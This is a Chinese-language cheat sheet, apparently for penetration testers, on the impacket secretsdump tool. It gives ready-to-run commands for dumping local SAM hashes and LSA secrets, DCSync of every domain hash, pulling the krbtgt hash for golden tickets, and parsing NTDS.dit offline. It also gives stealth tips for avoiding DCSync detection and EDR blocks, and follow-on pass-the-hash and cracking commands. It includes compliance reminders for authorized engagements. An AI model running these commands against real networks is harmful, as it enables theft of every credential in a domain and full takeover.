---
name: secretsdump
aliases: [secretsdump, secretsdump.py, sd]
tags: [凭据, DCSync, NTDS, 后渗透, impacket]
summary: impacket 的凭据提取工具，从 SAM 到 NTDS.dit 全覆盖
order: 10
---

## 帮助

### 连接目标

<domain>/<user>:<password>@<target>
  最常用写法。域账号带域名：corp.local/admin:P@ssw0rd@10.0.0.1

  本地账号就不带域名：administrator:P@ss@10.0.0.1

-hashes <LM:NT>
  用 NTLM 哈希代替密码。**LM 位一般留空**：-hashes :<32位NT哈希>

  常见错误是写成 `-hashes 31d6...:31d6...` 或者漏掉冒号，都会认证失败。

-k
  用 Kerberos 认证，配合 ccache 或 -aesKey。

-no-pass
  不带密码（用 -k 时必加）。

-aesKey <hex>
  AES 密钥认证（Kerberoasting 拿到 AES key 时用）。

-dc-ip <IP>
  指定域控 IP，解析不到域名时必加。

-target-ip <IP>
  目标 IP，-target 给主机名时用它覆盖。

### 提取范围

默认（不给参数）
  依次从 SAM、SECURITY、SECURITY 的缓存凭据里导本地账号哈希和 LSA Secrets。

-sam <文件>
  离线解析 SAM 文件（配合 -system）。

-system <文件>
  离线解析 SYSTEM 文件，提供解密所需的 bootkey。

-security <文件>
  离线解析 SECURITY 文件，拿 LSA Secrets 和缓存凭据（DCC2）。

-ntds <文件>
  离线解析 ntds.dit。

-just-dc
  只从 NTDS.dit 导域内所有账号哈希（远程 DCSync 的完整版，量大）。

-just-dc-ntlm
  只导 NTLM 哈希，不要 Kerberos 密钥。**实战中最常用**，文件小、够用。

-just-dc-user <账号>
  只导指定账号，比如 -just-dc-user krbtgt。拿金票据前必做的一步。

-history
  同时导出密码历史（NTDS 里的 pwdHistory）。想找"改过但没删干净"的旧密码时用。

-pwd-last-set
  显示密码最后修改时间，判断哪些是活跃账号。

-user-status
  显示账号状态（启用/禁用/锁定）。

### 执行方式与落地

-exec-method <方法>
  远程读取时用什么方式在目标上执行：smbexec（默认）/ wmiexec / mmcexec。SMB 被限制时换 wmiexec 试试。

-use-vss
  用卷影副本读取注册表 hive，绕过文件占用。默认会先试，失败再回落到直接读。

-outputfile <前缀>
  结果存文件，默认按时间戳命名。

-bootkey <hex>
  已知 bootkey 时直接给出，跳过自动提取。

-service <名称>
  只用指定服务名的注册表 hive（一般不用动）。

-ts
  输出里带时间戳。

-debug
  打印调试信息。认证失败时先加它。

### 结果格式解读

user:RID:LM哈希:NT哈希:::

  NT 哈希是最有用的那个 —— 可以直接 pass-the-hash，也能拿去离线破解。

  例：Administrator:500:<LM哈希>:<NT哈希>:::

domain\user:plaintext

  从 LSA Secrets 或缓存凭据里恢复出的明文（有的话）。

  $DCC2$10240#user#hash

  域缓存凭据，格式是 DCC2，只能离线破解，速度比 NTLM 慢得多。

## 示例

### 本地管理员哈希（最常见的起点）

```bash
impacket-secretsdump administrator:'P@ssw0rd'@10.0.0.5
```

或者用哈希：

```bash
impacket-secretsdump -hashes :31d6cfe0d16ae931b73c59d7e0c089c0 administrator@10.0.0.5
```

拿到本地 SAM 里的所有账号哈希和 LSA Secrets（可能含服务账号明文密码）。

### DCSync 导出域内全部哈希

```bash
impacket-secretsdump -just-dc-ntlm corp.local/da_user:'P@ssw0rd'@10.0.0.1 -outputfile dc_hashes
```

需要域管权限或 DCSync 权限（Replicating Directory Changes）。产出文件可能几十 MB，别直接 cat。

### 只拿 krbtgt

```bash
impacket-secretsdump -just-dc-user krbtgt corp.local/da:'P@ss'@10.0.0.1
```

krbtgt 的哈希 = 黄金票据。拿到后可以伪造任意用户的 TGT，有效期十年。

### 顺带看密码历史和账号状态

```bash
impacket-secretsdump -just-dc -history -pwd-last-set -user-status corp.local/da:'P@ss'@10.0.0.1 -outputfile full_dump
```

-history 会显著增大输出，但能翻出历史密码（很多系统还在用旧密码的变体）。

### 离线解析导出的 NTDS.dit

```bash
impacket-secretsdump -ntds ntds.dit -system SYSTEM -security SECURITY LOCAL
```

从卷影副本或备份里拿到文件后本地解析。**这条路径最安静** —— 不需要在 DC 上执行任何操作，也不会产生 DCSync 的网络流量。

### 离线解析 SAM/SYSTEM/SECURITY

```bash
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL
```

从 `C:\Windows\System32\config\` 拷出来的三个文件，本地解出本地账号哈希和缓存凭据。

### 用 ccache 走 Kerberos

```bash
export KRB5CCNAME=administrator.ccache
impacket-secretsdump -k -no-pass corp.local/administrator@dc01.corp.local -just-dc-ntlm
```

网络里禁了 NTLM 时只能这么走。注意主机名必须能解析（用 -dc-ip 或改 hosts）。

### SMB 被限制时换执行方式

```bash
impacket-secretsdump -exec-method wmiexec corp.local/admin:'P@ss'@10.0.0.5
```

smbexec 失败（比如 SMB 被 EDR 拦）时，换 wmiexec 常常能过。

## 笔记

### -hashes 的冒号别漏

新手最常踩的坑：

```bash
# 错：把 LM 和 NT 都填了
-hashes aad3b435b51404eeaad3b435b51404ee:<NT哈希>
# 对：LM 位留空
-hashes :31d6cfe0d16ae931b73c59d7e0c089c0
```

其实两个都填也能过认证，但从 hashcat 输出里直接复制容易带上格式差异。**统一用空 LM 位**，少一类问题。

### 输出文件别乱放

`-just-dc` 导出的文件里是**整个域的所有凭据**。落到本地后：

- 不要放在 git 仓库里（hint 的 check 会告警，这是好事）
- 不要放桌面/共享目录
- 用完按客户要求销毁，报告里写明存放位置和处理方式

这是最容易出合规事故的地方，不是技术问题。

### DC 上执行 vs 离线解析

| 方式 | 隐蔽性 | 前提 |
|---|---|---|
| DCSync 远程 | 中（有明确网络特征） | 需要 DCSync 权限 |
| 卷影副本 + 离线解析 | 高 | 需要文件读权限 |
| 直接读 ntds.dit | 低（文件被占用） | 基本不可行 |

现代环境里 DCSync 会被大量检测规则覆盖（DRSUAPI 的 GetNCChanges）。有条件就选离线解析。

### "ERROR_DS_DRA_ACCESS_DENIED" 怎么办

说明账号没有 DCSync 权限。检查：

1. 账号是否在 Domain Admins / Enterprise Admins
2. 是否有显式的 Replicating Directory Changes / Replicating Directory Changes All 权限
3. 是不是被 AdminSDHolder 保护了

没有权限就别硬试了，换本地提权路线。

### 缓存凭据（DCC2）破解很慢

`$DCC2$` 开头的哈希是域缓存凭据，PBKDF2-SHA1 迭代 10240 次。同样的字典，破解速度比 NTLM 慢 3-4 个数量级。

**现实预期**：常用弱密码能破出来，稍复杂的基本没戏。不如直接找别的地方要明文。

### 哈希怎么用

拿到 NT 哈希后有三条路：

1. **Pass-the-Hash**：`impacket-psexec -hashes :<NT> user@target`
2. **离线破解**：`hashcat -m 1000 hashes.txt rockyou.txt`
3. **票据伪造**：krbtgt 哈希 → 黄金票据；服务账号哈希 → 银票据

优先级：能直接用就别破解，破解只在需要明文（比如某些老系统只认密码）时才做。

### LSA Secrets 里的意外收获

很多人只关注 SAM 里的哈希，其实 `SECURITY` 里的 LSA Secrets 常有惊喜：

- 服务账号明文密码（`_SC_<服务名>`）
- 自动登录密码（`DefaultPassword`）
- 计划任务凭据
- VPN / RAS 凭据

拿到一个服务账号密码，往往比一堆哈希更有用 —— 它是明文的，能直接用在别处。

### 清理与合规

导出凭据属于最高敏感操作。做完必须：

1. 删除本地导出的所有文件（含临时 pfx/ccache）
2. 清理目标上可能留下的服务/临时文件（smbexec 会建服务）
3. 报告中列出提取范围、存放位置、销毁确认

护网里这类操作要不要做、做到什么程度，事先跟甲方确认清楚。**技术能做和应该做是两件事。**
